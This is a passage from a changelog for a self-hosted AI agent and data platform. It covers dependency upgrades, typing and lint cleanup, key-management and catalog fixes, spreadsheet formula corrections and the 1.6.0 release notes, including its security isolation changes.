- **Vitest 3 → 4.1.11**, which clears the critical `tinypool` and `@vitest/mocker`
  advisories. Not 5: Vitest 5 needs Node 22.12, and this project supports Node
  20.19. Vitest 4's `maxWorkers` replaces `poolOptions.forks.maxForks`.
- **Nodemailer 6 → 10.** The SMTP path is now tested end to end against a
  server on loopback.
- **Overrides** force fixed versions that four libraries pin: `axios`,
  `image-size`, `katex` and `argparse`. Each is explained in SECURITY.md.
- **The doc generator's `cairosvg` 2.7.1 → 2.9.0,** and CI's
  `actions/checkout` v4 → v7.
- **The PDF and DOCX readers are served by the app** (R321). They were imported
  from esm.sh and jsdelivr at upload time: offline installs could not read an
  upload, and the versions fetched (pdf.js 4.7.76, mammoth 1.8.0) were not the
  audited ones in the lockfile (4.10.38, 1.13.0). The build now copies them into
  `public/vendor`.
- **Lint has no warnings, and a new `any` is an error** (R356). The last ten
  were test doubles: fake query chains now have a `Chain` type, fake promises
  with a `select` are built with `Object.assign`, and the Kubernetes tests type
  the manifest fields they read (the CronJob's nested pod included).
  `@typescript-eslint/no-explicit-any` is now an error, so `npm run lint` fails
  on a new one. Where `any` is the honest type, a disable comment beside it
  says why; about 93 such comments remain.
- **No `any` left in the application code** (R355). Bedrock's stream events
  and the stored-credential read are typed; a stored credential that is not
  `{ ciphertext, iv }` now says to save it again, instead of failing inside
  the decryption. The credential save is checked against the schema. The chart
  tooltip has shadcn's own recharts typing back. The tool registry's handler
  arguments stay "whatever the model sent", with the reason beside them. Lint
  warnings 22 to 10, all in test files.
- **Trace, approval and dataset code reads JSON as JSON, not `any`** (R353).
  The trace log's payloads and tool calls, an approval's payload, the trace
  seeder's rows, the node inspector's MCP list and the uploaded rows are typed.
  The Traces page reads each tool call as an object, and no longer renders a
  tool name that is not text. Lint warnings 36 to 22.
- **Server functions declare their input with `validator()`** (R349), the name
  TanStack Start 1.168 gave `inputValidator()`, which it deprecated. The 396
  calls used the old name, so each build printed 1,173 deprecation lines: more
  than half its log, burying any new warning. The build log goes from 2,150
  lines to 977. A test keeps the old name out.
- **JSON columns are read as the objects they hold, not `any`** (R347). The
  integrations page's config, an agent's tools in its export, and an imported
  agent file go through `recordOf` and `textOf` (`lib/jsonRecord.ts`). A tools
  value that is not an object no longer exports tools named after its indices,
  and a file holding a JSON array is refused rather than imported with every
  field defaulted. Lint warnings 55 to 37.
- **Component files export only components** (R346). React Fast Refresh
  reloads the whole page when a component file also exports a helper, a
  constant or a hook; the linter flagged 51 such exports. Helpers, constants and
  hooks moved to modules of their own (chart and number formatting, the world
  atlas, the docs navigation, the BI model preference); two became private and
  two dead exports went. The theme and layout providers moved out of their hooks, and the
  confirm dialog's host moved out of `confirm-dialog.ts`, which the 57 call
  sites import. The host now connects through `connectConfirmHost`, and a new
  test drives it. Lint warnings 117 to 55, all `no-explicit-any`.
- **The docs check fails when it cannot read the sidebar** (R346). It read the
  rail's groups out of `DocsShell.tsx`. After the rail moved, it found none and
  still reported no problems. It reads `docsNav.ts` now, and an empty read is an
  error.
- **Email templates are checked against their own props** (R345).
  `defineTemplate` keeps a template's component, subject and preview in step.
  The contact route's database client is typed with the schema. A new test
  renders every registered template as its callers do. Lint warnings 127 to 117.
- **The MCP code reads JSON-RPC as JSON, not `any`** (R344). One `RpcMessage`
  type for every message the MCP code reads. The tool-list normaliser is one
  copy, shared by the probe and the server; the probe had kept a second. 24
  `any`s gone; lint warnings 151 to 127.
- **The browser checks load each page once before they start** (R343). The
  server answers its health check before it has rendered a page. With four
  checks starting at once on a cold, loaded machine, the first page loads took
  24 to 55 s, and one ran past its 60 s budget in three local gates.
- **69 `any` types replaced by the types the values have** (R342), in the agent
  form, analytics, quality trends, the dashboard's activity chart, knowledge,
  the playground and the swarm tracer. Recharts is imported as it is: the casts
  written for React 19's typing were no longer needed. Lint warnings go from
  220 to 151.
- **Prettier 3.9's** formatting is applied, in 46 files. `react-refresh` 0.5
  flagged every route file's page component; route files are hot-reloaded by
  TanStack's router plugin, so the rule is now off under `src/routes/` only.

### Fixed

- **The self-hosted install could not finish on Windows, and could break on any
  machine.** From a Windows folder, Postgres stalled in its first-time setup; a new
  install there now keeps the database in a Docker volume. The stack and the
  Supabase CLI were both taken from "latest", so upstream changes broke installs
  with nothing changed here; both are now pinned to proved versions, and only
  Supabase's `docker` folder is downloaded rather than the whole repository. A
  slow first start now waits and tries five times. Line endings stay intact on
  Windows, a quote in the admin password no longer breaks account creation, and the
  fallback that could never work on the current stack has gone. `docs/INSTALL.md`
  has an entry for each of these.
- **`PERSIST_PROMPT_BODIES=false` did not reach a server run's link previews**
  (R449). A deployed or scheduled run kept what passed between its steps with the
  setting off; a canvas run did not. Both drop it now.
- **A generated image's cost reached no budget** (R448). An image turn wrote
  `null` to `response_payload`, which is `NOT NULL`, so the whole trace row was
  refused and the only sign was a line in the server log. It writes `{}` now.
- **The customer keys round's findings** (R439, R438's second UI round).
  The credential key card counted every value written before the migration
  "on an older key"; they are on the current deployment key, and are counted
  as "on the deployment key, not yet on their owner's key" now, beside a
  fingerprint labelled **Deployment key**. The audit page called a customer
  key's fingerprint a "data key"; it names the kind of key, and shows what an
  assignment moved. An assignment refused for one member said "are"; AWS KMS
  refusals read "is disabled.. The key"; each key's Check and Destroy buttons
  now say which key they act on.
- **Slack workspaces, Teams bots and signed embed viewers were left out of
  key rotation** (R438). The re-encrypt sweep and the credential key card's
  counts work from a list of the tables that hold ciphertext, said to be
  derived from every call site; the three had been added since without it.
  After a rotation, a Slack bot token or signing secret, a Teams app password
  and an embed viewer secret stayed on the old key, uncounted, and stopped
  working when the old secret was removed. They are swept and counted now,
  and a test holds the list to the code that writes ciphertext.
- **OCI Generative AI requests could not be sent** (R437, found by the
  emulator test). The adapter signed its requests correctly but also set
  `content-length` as a header, which Node's fetch refuses ("invalid
  content-length header") when an undici dispatcher carries the request, and
  the guarded fetch always gives it one. It now signs through the shared OCI
  signer, which signs the length and lets fetch send it, and it reads a
  PKCS#1 (`BEGIN RSA PRIVATE KEY`) API key as well as PKCS#8.
- **A query on a mount of a catalog that is not attached says which catalog
  and why** (R436, found in R428's second UI round). A catalog detached
  because its name had stopped resolving privately answered a query on its
  mount with the engine's `Catalog "ice_432b…" does not exist!`, naming
  neither the catalog nor the rule. After the sync and retry the statement
  already made, it now says "This statement reads the Iceberg catalog
  "r428_flip", which is not attached:" and the reason shown on the catalog's
  row (the private-path refusal, or the endpoint's own failure). Someone
  reading a shared mount hears the catalog's name and that its owner can see
  why, not its endpoint.
- **Explore's search box and Filter narrow the objects listed, at every step
  of a search around** (R434, found from the UI). After **Search around →
  orders** the box still said "Search customers", and it and Filter still
  narrowed the customers while the table listed orders: an order's status
  could not be filtered on at all. Now they follow the type listed; what
  narrowed the sets before stays on the trail ("Customers (1 filter) →
  orders (1 filter) → contains") and in the query, and stepping back makes it
  editable again.
- **The ontology graph's panel no longer covers the graph, and the wheel
  scrolls the page** (R434). The selected object's panel floated over the
  canvas's left third; it sits beside the canvas now (below it on a narrow
  screen) and says how to read the graph when nothing is selected. A page
  scrolled with the pointer over the graph stopped dead because the wheel
  zoomed it; the wheel scrolls the page, and Ctrl + scroll or a pinch zooms
  (a plain scroll over the graph says so).
- **The ontology graph is laid out, complete and readable** (R433, found from
  the UI). New objects were spread round a ring about the start, so an
  order's lines landed on the far side of the customer and edges crossed the
  middle, and expanding a second order stacked its objects exactly on top of
  the first's. A link between two objects on screen was drawn only if one of
  them had been expanded (an order line and its product had nothing between
  them). A click always grew the graph and a double-click grew it twice. The
  start picker said "No objects" while loading and when the lookup failed,
  and two customers with one name looked the same. Now: objects drawn stay
  put and new ones appear beside the object they came from, with nothing
  overlapping; every link among the objects shown is drawn; a click selects
  an object and lists its relationships named from its side (a customer's
  orders), a double-click or Expand grows the graph, Shift-click shows the
  path between two objects; 1, 2 or 3 steps out; Hide, Start here and All
  labels; which objects have more links than shown, and any link that could
  not be followed, are named. The walk asks once per type and link at each
  step instead of once per object, and the object panel says "Order line
  271", not "271".
- **A data key made for one key provider no longer retires another's**
  (R432, found from the UI in R431). Creating an Azure Key Vault data key
  retired the AWS KMS one, so going back to `KMS_PROVIDER=aws` would have
  refused to start with no data key. Each provider's data key is now kept;
  the settings card lists the others ("Also kept", read only with their own
  `KMS_PROVIDER`). The card also stopped saying "These still decrypt" about
  values on a key the server does not hold (another provider's data key, or
  a secret dropped from `PROVIDER_CREDS_SECRET_OLD`): it counts them apart,
  in red, and names the key. KEY_MANAGEMENT has a new section, Changing key
  providers: rotating within a provider, moving the app to another cloud
  while keeping the key (workload identity federation), and moving the key
  between two external providers, which is a re-key in this release.
- **A key provider that cannot unwrap at boot now stops the server** (R430,
  found from the UI). With `KMS_PROVIDER=vault` or `aws` and the provider out
  of reach, every worker refused to start and the primary replaced it at once,
  for ever, while Docker reported the container as running; and a worker
  bound the port before its keyring check, so it took requests until the
  check failed. The check now runs before the port is bound, a refusing
  process exits with code 78 (`EX_CONFIG`), and when no worker has come up
  the whole server stops with that code, so Docker shows `Restarting (78)` and
  Kubernetes `CrashLoopBackOff`, with their back-off. A replacement worker
  that meets an outage while the others serve waits instead, from one second
  to a minute, and the serving workers carry on.
- **A `KMS_REQUIRE_PRIVATE` refusal says what to check for KMS** (R430). It
  ended "send model traffic through the proxy", the model providers' advice;
  it now names `AWS_ENDPOINT_URL_KMS`, the endpoint's private DNS and
  `HTTPS_PROXY`. The audit log named the refusal's user as "deleted account";
  the app itself is the actor now (`system:kms`), and the Detail column shows
  the reason. A data key's creation names its key and fingerprint there too.
- **The credential key card names the key once** (R430). Under
  `KMS_PROVIDER=aws` the key's ARN appeared five times.
- **A Data Catalog source name the server refuses is said in words** (R423).
  A name with parentheses passed the Add source wizard's Continue, and Connect
  & crawl then showed the validator's issue JSON in the dialog. The wizard now
  checks the server's own rule beside the name field ("Letters, numbers,
  spaces, - _ . only", 60 characters at most) and holds Continue until it
  passes, and a validator error that does reach the dialog is shown as its
  message after the field's label. The name's placeholder, "Data lake (raw)",
  was itself a name the server refuses; it is "Data lake raw" now.
- **A Data Catalog Iceberg source with a `{{secret:NAME}}` token crawls**
  (R419). The token was resolved for the create-time test and stored as typed,
  so every crawl sent the literal braces as the bearer token. It resolves at
  crawl time now, as the source's owner.
- **The swarm docs said private addresses are refused by the HTTP node**
  (R419). They are allowed unless `BLOCK_PRIVATE_NETWORK_FETCH=true`; only
  link-local and cloud-metadata addresses are always refused. The page says so.
- **The bundled Qdrant is searched on every install, and keeps itself in step
  with Postgres** (R417). Installs whose `.env` predated 2026-09-15 never got
  `QDRANT_URL`: Qdrant ran and nothing searched it, RAG Settings called it "not
  configured", and Monitoring said "No problems detected". The installers now
  add `QDRANT_URL` and `VECTOR_STORE` when absent (a value already there is a
  choice), and Monitoring marks an unwired Qdrant degraded. Switching is safe
  because the index no longer has to be complete to be trusted blindly:
  - retrieval counts each collection on the index against Postgres and searches
    Postgres's own copy of the vectors for any that differ — the same vectors,
    so the same answers;
  - a collection out of step is repaired by id from Postgres, never emptied
    and never re-embedded, at query time and by a scheduler sweep
    (`VECTOR_INDEX_SYNC_MINUTES`, default 10);
  - when Qdrant does not answer, retrieval searches Postgres instead of
    dropping to keyword search;
  - Re-index rewrites by id while retrieval keeps answering, and the admin
    panel shows collections in step and vectors expected against held.

  On the install where it was found, the first pass copied 105 vectors and the
  panel read 21 of 21 collections in step; Qdrant counted the next question's
  search, and with Qdrant stopped the agent still answered from the same
  document.

- **Monitoring no longer says the scheduler has stopped while it runs.** With
  the default eight workers, each pass runs in whichever worker takes the
  scheduler lease. The Scheduler row read the last pass from the memory of the
  worker that served the page. So it alternated between "Last pass 42 minutes
  ago — the scheduler has stopped" and "No pass in the 18 minutes since this
  process started", while another worker passed every minute. The same was
  true of every instance but one behind a load balancer. It now reads when the
  latest pass began anywhere, from the lease, as `/api/metrics` already did. It
  says "stopped" only when no worker or instance has passed for five minutes.
  A failure in this worker's own recent pass still shows. "Since this process
  started" now counts from the process's start, not from the first visit to
  Monitoring.
- **An ontology's header stops saying "draft has changes" once the draft
  matches the published version again.** It stayed after any save until a
  reload: the page assumed every save made a change, and the server compared
  the two models byte for byte, which the database's key order defeats. The
  server now compares them as JSON values, on load and in every save's answer.
- **Enterprise Ontology, after its first live UI round.** Asking a question
  replaced the whole page with "Something went wrong": the Ask tab's scroll
  effect returned `scrollIntoView(...)`, which current Chromium answers with a
  Promise, and React called it as the effect's cleanup (a new sweep test keeps
  every effect in the app from returning a scroll, timer, animation or promise).
  Ask then refused "revenue by customer segment" as a fan-out although Order →
  Customer is to-one: the AI catalog now lists every safe grouping per metric
  with the exact path, and a time grain put on a non-date grouping is dropped.
  Approving an action after requesting it from an object showed the form again
  instead of "Waiting for approval", and the approval card printed the key as
  JSON. Implied rules said "looks like a EmailAddress" and checked VIP customers
  twice; rule examples now show the values the rule read. Keys print as labels
  (Order 1063, not 1,063), months as "Jan 2024", the graph frames itself as it
  grows and names only the hovered node's links, a single object no longer
  shows "Orders 1", and grouping no longer offers Order → Shipment → Order. An
  ontology can be renamed from its title, and an owner's ontology names are
  unique (agents tell them apart by name; two samples were both "Northwind
  Outfitters"). A sample that fails part-way now removes its schema. The Audit
  Log row shows where a lakehouse statement came from (`via ontology:ask`).
- **A provider credential the form refuses says which field, in words.**
  Saving Bedrock, Vertex AI, Azure OpenAI, OCI Generative AI or Claude Platform
  on AWS with a value the save schema rejects showed the schema's raw issue list
  in the toast and the dialog — for an OCI private key pasted short,
  `[{"origin":"string","code":"too_small","minimum":40,"path":["oci_genai","privateKeyPem"],…}]`.
  Each failing field is now one sentence, named as the dialog names it: "Private
  Key (PEM) is too short — paste the whole PEM file, from its -----BEGIN line to
  its -----END line." **Check network path** and the credential delete answer
  the same way.
- **A provider key whose test failed can be removed.** A failed Test & Connect
  still stores the key (inactive, so it can be fixed without retyping), but the
  card offered no Disconnect for it, so the key could never be deleted — which
  matters more now that a private-path refusal is a failed test. Such a card now
  has Disconnect. A provider you had already disconnected no longer shows
  "Saved — last test failed": disconnecting empties its row, and an emptied row
  is no longer counted as a saved key.
- **The Data Catalog says it is still loading your local and connected-app
  tables, instead of looking empty** (R384). Those tables arrive a few seconds
  after the crawled ones — about seven on a fresh load here, a third of the
  catalog — and until then the page read as if you had none: the Local tables
  count was a bare "…", a connected app's source wasn't in the list at all, the
  table looked complete, and choosing Local tables said "No assets match" (an
  account with only local tables was even told "Nothing cataloged yet — add a
  data source"). Now the Local tables count shows a spinner, a "Checking
  connected apps" row stands in until the apps are known, a banner over the
  list says the rest is on its way, the count reads "… so far", and an empty
  result that could still fill in says it is loading rather than that there is
  nothing.
- **A failed read of the Iceberg catalog list no longer detaches every
  catalog** (R372). Each engine connection syncs its attached Iceberg catalogs
  against their list every 15 seconds, and a read of that list that failed was
  taken for an empty list: every catalog was detached, and queries on mounted
  Iceberg schemas failed until a later sync attached them again. A list that
  cannot be read now changes nothing.
- **A website source no longer deletes a page that failed to load once**
  (R371). A page answering 503, 429 or timing out during a sync was taken for
  removed from the site: its document, chunks and access list were deleted,
  to be fetched and embedded again on the next good sync. Now a sync that
  could not read every page removes nothing, keeps the documents it did not
  see, and the source card says so. A page that is gone (404, 410) or no
  longer public (401, 403) is still removed.
- **A catalog source whose last crawl failed says so on the page** (R370). It
  showed a red dot 6 px wide and the reason only in a hover title, so a
  scheduled crawl that failed overnight told nobody. The source's row now
  reads "failed", and a bar above the assets says which source failed and why,
  with a Re-crawl button for its owner.
- **A catalog crawl that cannot read an Iceberg catalog no longer empties it**
  (R369). Every failure in the crawl was passed over, so a catalog that was
  down read as one with no tables: the crawl said "0 assets · 2 removed",
  marked the source ready, and deleted every asset it had catalogued, with
  their owners, descriptions and tags. Now the crawl fails with the reason and
  removes nothing; a namespace or table it could not read keeps what was
  catalogued from it, and the crawl says how many parts it could not read.
- **An Iceberg catalog that cannot be reached says where and why** (R368).
  Adding one to the Data Catalog at an address that did not resolve showed
  only a toast reading "fetch failed", and the dialog then showed nothing. It
  now says "https://… could not be reached: its host name does not resolve"
  (or that the connection was refused, timed out, or its certificate was not
  accepted), and keeps that in the dialog. A catalog request now gives up
  after 30 s instead of waiting as long as Node does, and the wizard's last
  step describes an Iceberg catalog rather than an S3 bucket with no path.
- **Calls to a running Builder MCP server take half the time** (R367). Each
  request through `/api/mcp/s/<slug>` spent 1.2 to 1.5 s before the server saw
  it, mostly database round trips made one after another and a re-probe of a
  sandbox the request before had just proved serving. The independent reads now
  run together, a sandbox seen serving in the last 30 s is not re-probed, and
  its activity is written every 30 s rather than on every call: a warm request
  now takes about 0.5 s, and a session's three about 2 s instead of 3.8 s.
- **A Builder deploy that fails its handshake stops its sandbox** (R366). A
  server that started but did not answer as an MCP server left its sandbox
  running under an app marked Error, holding its CPU and memory until the idle
  reaper took it, and listed nowhere an owner could see. It is now stopped, as
  a failed start already was, and its output is kept for the Logs tab.
- **A gateway key's model calls carry the key's name** (R365). A call
  through a key to a bare model was listed on Traces and in the audit log as
  "Playground", like a turn typed in Agent Chat, so a key's traffic could not
  be told from the owner's own. It now reads `Gateway: <key name>`; a call to
  an agent still carries the agent's name.
- **Streamed answers stream again in the production server** (R364). Its
  compression matched `text/event-stream`, and gzip holds its output until the
  stream ends, so Agent Chat's answer appeared all at once when it was done,
  and an AI-gateway call with `stream: true` sent its first byte when its
  answer was complete. Event streams are no longer compressed; pages, JSON and
  static files still are.
- **A caller who hangs up is recorded as stopped, once, not as a failure**
  (R363). An AI-gateway call cut before its answer started tried the next
  model in the fallback chain for nobody and was audited as an error; one cut
  mid-answer was not audited at all. Behind both, the chat turn's trace was
  rewritten as "error: Invalid state: Controller is already closed", even over
  an answer that had finished. Each is now one `gateway.chat` row and one
  trace, both reading stopped, with what was spent counted. The audit log says
  STOPPED, and a gateway answer that did not finish is never cached.
- **A browser that leaves mid-request is no longer logged as a server fault**
  (R362). Reloading a page while its requests were in flight printed an
  "Error: aborted" or `AbortError` stack marked `status: 500, unhandled: true`
  in the app's log, one per request cut. The server now knows which errors are
  its own client leaving and does not print them; every other error is printed
  as before.
- **The MCP Builder page says when a server call fails** (R361). A call that
  did not answer (a dropped connection, a refused request) left Deploy
  disabled for good with no message, and Stop, Approve, Restore, Public,
  Register, Unregister and Revoke silent. Each now says what failed, and
  Deploy is enabled again. Stop and Unregister also no longer say "Stopped" or
  "Unregistered" over a refusal, Revoke says when a key was not revoked, and
  the logs, keys, versions and secrets say when they could not be read.
- **Test connection and Refresh end the MCP session they open** (R360). The
  probe opened a session, listed the tools, and left it open; for a Builder
  server, each press left a session row behind. It now ends the session on
  every way out, as the agents' MCP client already did.
- **The contact page says when this instance cannot send it** (R358). With no
  `CONTACT_ADMIN_EMAIL`, the page took a whole message and then answered 500
  "Contact form is not configured." It now says so above the form before anyone
  types, offers the email address instead, and holds the Send button; the API
  answers 503 with the same sentence. `GET /api/contact` reports whether the
  form can send, without revealing the address.
- **A chat turn's trace shows the tools it called** (R354). Every trace row
  `/api/chat` wrote said `tool_calls: []`; the calls were only in the raw
  request payload, so the Traces page's Tool Calls section never appeared for
  a chat turn. The row now records each call and its result.
- **A message sent right after New Chat stays out of the previous chat**
  (R352). New Chat switched to the new conversation only once its insert came
  back. A message sent in that moment was saved to, and answered in, the chat
  that had been on screen, with its history, while the new chat showed only
  the reply. New Chat now leaves the old chat first, so the message box is
  disabled until the new one exists. If the new chat cannot be made, it
  returns to the old one.
- **An agent's conversation summary keeps up past 500 messages** (R350). With
  short-term memory, an agent is sent the last messages (20 by default) and a
  summary of everything older. The summary was folded from the conversation's
  first 500 messages, so past 500 it stopped at message 480 for good, and
  everything after 480 and before the window dropped out of what the agent was
  given. It now folds forward from where it stopped, at most 100 messages a
  turn. A failed read no longer looks like "no summary yet", which made the
  next fold replace the stored summary; a failed save is reported.
- **An agent with no knowledge base is no longer told one was searched** (R348).
  Every agent turn ran the knowledge-base search, and an agent with none was
  told "A knowledge base is attached to this assistant and was searched … It
  returned no matching passages", and to say it could not find the answer in
  the documents. Asked to repeat a message back, such an agent answered "I could
  not find the information you are looking for in the available documents."
  Each such turn also logged a `kb.search` in the audit log. The search now
  reports how many knowledge bases it covered; an agent with none gets its own
  system prompt, no audit row, and, from the `kb_search` tool, "No knowledge
  base wired" rather than "No matching documents in any connected knowledge
  base".
- **SQL Chat shows the SQL it ran** (R347). On the Data Catalog's Workbench, a
  question answered by running SQL showed the answer and no tool chip. The page
  read the chat stream with a reader of its own that never saw the tool events;
  it now uses the shared one, and each call shows its SQL, its result and
  whether it succeeded (Running, Success, Error, or No result once the answer
  has ended without one).
- **The agents list says "Guarded" when the guardrails are enforced** (R347).
  The badge checked four settings of its own. An imported agent whose only
  guardrail was PII redaction had its prompts redacted and showed no badge; a
  guardrails object with nothing set showed one. It now asks the enforcer's own
  question of the enforcer's own reading.
- **Sheets: an older Excel file's formula whose function answers with several
  values** (R338). Typed in one cell in Excel 2019 or older, `=LINEST(B2:B7,A2:A7)`
  showed the slope, `=ROW(A2:A4)` showed 2 and `=INDEX(A2:B7,0,2)` showed the cell
  in its own row. Imported here, they spilled, mostly into `#SPILL!`. They now
  take Excel 365's `@` (`=@LINEST(…)`) and show what older Excel showed. A range
  that INDEX, OFFSET or INDIRECT answers with is read in the formula's own row
  by `@`, as Excel's `@` reads it. A download gives the formula back without the
  `@`.
- **Sheets: TREND and GROWTH with several x columns** (R337). They fitted one
  x, from formula.js. A TREND over two x columns was #NUM! where its answer is 34. GROWTH over the collinear columns in Microsoft's GROWTH article gave
  29558.23 where Excel gives 472.432432563203.
- **Sheets: SLOPE, INTERCEPT, FORECAST, CORREL, PEARSON and RSQ on data that do
  not vary** (R337) were #NUM!. Their pages give #DIV/0!, or #N/A where there
  are no pairs at all.
- **Sheets: ROW and COLUMN of a range gave its first row or column** (R337).
  They now give every one, as Excel's do, so
  `=SUMPRODUCT((A1:A9="x")*ROW(A1:A9))` sums the matching rows, and LINEST's
  page's polynomial form `x^COLUMN($A:$C)` works.
- **Sheets: YEARFRAC's European 30/360 and its leap years** (R335).
  YEARFRAC(2009-01-01, 2009-12-31, 4) was 1, where a 31st counts as the 30th
  and Excel gives 359/360. Any span ending on January 29th was counted over a
  366-day year: 2009-01-01 to 2009-01-29 was 28/366, not 28/365. YEARFRAC now
  uses the securities functions' day counts.
- **Sheets: a General number wider than its column showed ####** (R334). Excel
  rounds such a number to fit, with fewer decimals and then in scientific
  notation, and shows #### only when nothing fits. CHISQ.TEST's 0.000308192017
  was `##########` in a default-width column where Excel shows `0.000308192`. A
  number with a format of its own still shows ####, as in Excel.
- **Sheets: functions of one value given a range** (R329). Only a first list of
  functions worked element by element, so `=SIN(A1:A3)`, `=SUM(SIN(A1:A3))`,
  `=PMT(r,n,-B2:B9)` and about 160 others were `#VALUE!`. `=GAMMA(A1:A3)`,
  `=CEILING.MATH(A1:A3)` and the complex-number functions answered for the
  first cell alone. Every function whose arguments take one value now answers
  for each cell, as in Excel. Values Excel's documentation refuses now get the
  error it names, where they had a number (`NORM.INV(0,0,1)` was -141.4,
  `ROMAN(4000)` "MMMM") or another error (`FACT(-1)` was `#VALUE!`). And
  NETWORKDAYS and WORKDAY take holidays across a row: `{46301,46302}` and
  `B1:C1` were `#VALUE!`.
- **Sheets: four answers that differed from Excel** (R327). The comparison
  operators now compare numbers to 15 significant digits (`=0.1+0.2=0.3` is
  TRUE); UPPER and LOWER change case one character for one (`=UPPER("straße")`
  is `STRAßE`); `INDIRECT(text, FALSE)` reads R1C1; and AGGREGATE, which was
  `#NAME?`, takes Excel's 19 functions and 8 options.
- **Provider logos came from three third parties, and four never loaded**
  (R326): Integrations and Model Registry fetched them from jsdelivr,
  huggingface.co and groq.com, and the Cohere, DeepSeek, ElevenLabs and
  Mistral URLs had never existed. The logos (Simple Icons, CC0) are now served
  by the app; Cohere and Groq, which have no mark there, show their icon.
- **A stream closed twice inside Node's fetch ended the server** (R325): undici
  can throw "ReadableStream is already closed" from a microtask when a response
  body is cancelled mid-read, which killed a worker, with every request and
  swarm run it held (or the whole server with `WEB_CONCURRENCY=1`). That one
  error is now logged and survived; every other uncaught exception still ends
  the process. Found by the new browser checks.
- **The swarm canvas's node inspector pruned only the first node it showed**
  (R323): its mount effect removes MCP servers that no longer exist from the
  node's selection, and selecting another node kept the same mount. It is
  keyed by node id now. Found reading the fourteen react-hooks lint warnings,
  which are now none (235 warnings to 220).
- **A notebook's first run on a slow host failed over a running kernel** (R322).
  The gateway gave a kernel create 20 s; a slow first boot finished after
  that, started the kernel anyway, and every retry was refused ("Resource
  Limit"). A slow create is now waited for, within one budget
  (`KERNEL_CREATE_TIMEOUT_MS`, 28 s, inside the browser's 30), and never
  asked for twice. Rebuild the `agentswarms/notebook-gateway` image.
- **One approval, approved in two tabs (or by two approvers), ran the rest of
  the swarm twice** (R317): staged, the step after the approval made two model
  calls and the run recorded two results. The inbox now decides only a pending
  approval, and a decision resumes its run once. A resume whose run was
  cancelled meanwhile runs nothing, where it used to run as a new run.
- **A model saved inside `with start_run(...)` was erased by the block's own
  `finish()`** (R316), so the run could not be registered, and metrics logged
  from several threads at once kept only some keys (5 of 20, staged). Log and
  finish are now one locked statement each, and `finish` writes only what it
  is sent.
- **Costs below a millionth of a dollar lost their digits** (R318): a $0.0000046
  call was stored as $0.000005. The five cost columns are now unconstrained
  `numeric` (a migration), and Agent Chat's turn total keeps twelve significant
  digits.
- **An edit kept the result of what it replaced** (R319): a data monitor's
  changed rule kept the old rule's "ok", and an app source saved with new
  credentials kept the old ones' test result. Both reachable only through the
  API.
- **Three late status writes** (R320): a finished runtime session read
  "stopped" once its sandbox was cleaned up; an MCP deploy could write "ready"
  over a Stop pressed as the server came up; registering an open run could
  rewrite "failed" as "finished".
- **Re-crawl pressed twice at once crawled the catalog source twice** (R315):
  two crawls, two audit entries, and any schema change announced twice. A crawl
  now claims its source, and a second press is told one is already running. A
  crawl that died leaves its claim; another may take it after
  `CATALOG_CRAWL_LEASE_MINUTES` (60 by default).

## 1.6.0 — 2026-10-06

**Spreadsheets under Data & BI, a Settings page, and the product doing what it
says.** Over three hundred commits since 1.5.0. Sheets is new: a spreadsheet
with Excel's formulas over lakehouse tables. Most of the rest was found by
using the product the way people do: edits that are no longer lost, failures
that say so, runs that end the way they report, and sandboxes that no longer
hold the lakehouse's credentials. **Nine migrations** — run
`npx supabase db push` after pulling.

### Upgrading

- **Run the migrations.** Eight are for Sheets; one lets a SQL model say it
  was edited since its last build.
- **Reload open tabs after upgrading.** An editor's save now carries the
  version it was editing. A save from a page opened before the upgrade carries
  none, so it is refused with a message to reload, rather than written over
  whatever was saved since.
- **New settings,** all optional, with defaults that need no change:
  - Sheets: `SHEETS_MAX_CELLS`, `SHEETS_PAGE_ROWS`, `SHEETS_UPLOAD_MAX_MB`,
    `SHEETS_IMPORT_MAX_SHEETS`, `SHEETS_EXPORT_MAX_ROWS`,
    `SHEETS_VERSIONS_MAX`, `SHEETS_VERSION_INTERVAL_MINUTES`, and for its
    assistant `SHEETS_ASSIST_MODEL`, `SHEETS_ASSIST_PER_MINUTE` and
    `SHEETS_AI_FILL_MAX_ROWS`.
  - Sandboxes and the lakehouse: `LAKEHOUSE_SANDBOX_IO_TIMEOUT_MS`, and for
    the Spark cluster's per-run credential `LAKEHOUSE_STS_REQUIRED`,
    `LAKEHOUSE_STS_DURATION_SECONDS`, `LAKEHOUSE_STS_ENDPOINT` and
    `LAKEHOUSE_STS_ROLE_ARN`.
  - `SWARM_CANCEL_POLL_MS` and `KB_SYNC_LEASE_MINUTES`.

### Sheets

A spreadsheet under Data & BI, with its own grid and formula engine.

- **Excel's formulas,** including dynamic arrays and spill references,
  named ranges, array formulas element by element, and the financial,
  statistical, engineering, complex-number and database families. Results
  match Excel's at its edges: 15-digit numbers, its rounding, and dates
  before 1900-03-01.
- **Sheets over the lakehouse:** a grid, a table sheet backed by a lakehouse
  table, and a query sheet — a SELECT whose variables a cell can steer.
- **Excel and CSV in and out,** keeping formulas, what Excel computed,
  formats, notes and dynamic arrays.
- **The working tools:** formatting and number formats, charts redrawn from
  the cells, conditional formatting, data validation, filter and sort, Find
  and Replace, freeze panes, Paste special, Text to columns, Remove
  duplicates, the fill handle's series, inserting and deleting cells, hidden
  sheets, cell notes, and a workbook's version history.
- **Sharing** to view or edit, with chosen sheets and rows kept back; a
  gallery with thumbnails; sample workbooks; and an assistant in the
  workbook, with Fill with AI.

### Settings, themes and keyboard shortcuts

Contributed by @theniteshdev in #77.

- **A Settings page,** reached from the profile menu or Ctrl/⌘ + comma, with
  Account, Layout, API Keys and Theme tabs. API Keys lists and creates the
  real swarm API keys; Account shows the month's spend against the budget
  cap.
- **Themes** can follow the system, and take an accent colour.
- **Layout preferences:** workspace density and the default swarm view.
- **Keyboard shortcuts** from one registry: a question mark lists them, and
  G followed by a letter goes to a page. The list opens by itself once, on a
  first visit.
- **One profile editor,** shared by the Account page and Settings, which
  keeps its earlier fixes: unsaved edits are named and kept, and a profile
  that could not be read is not offered as a blank form.

### Security and isolation

- **Sandboxes hold no lakehouse credential.** A pipeline's lakehouse reads
  and loads go through the app (R227). ML training and scoring fetch their
  artifacts through signed URLs (R231). The shared Spark cluster is served
  each call's own credentials, which the object store limits to one run's
  files where it supports STS (R229, R230).
- **Access checks fail closed** when they cannot be read. That covers
  lakehouse row and column policies, through Iceberg publish and a reader's
  SUMMARIZE too (R223, R224). A failed read no longer opens kernels to
  everyone or stops every MCP server (R249). It no longer lets the budget cap
  slip (R250), or deletes the audit trail (R252).
- **The lakehouse's statement checks reach further.** A write statement may
  not call a table function (R226), and a pipeline's lakehouse nodes get the
  SQL editor's checks (R225).
- **Identity and keys.** A SCIM deprovisioning that removed no one no longer
  answers 200 (R248). An API key restricted to one agent is saved that way
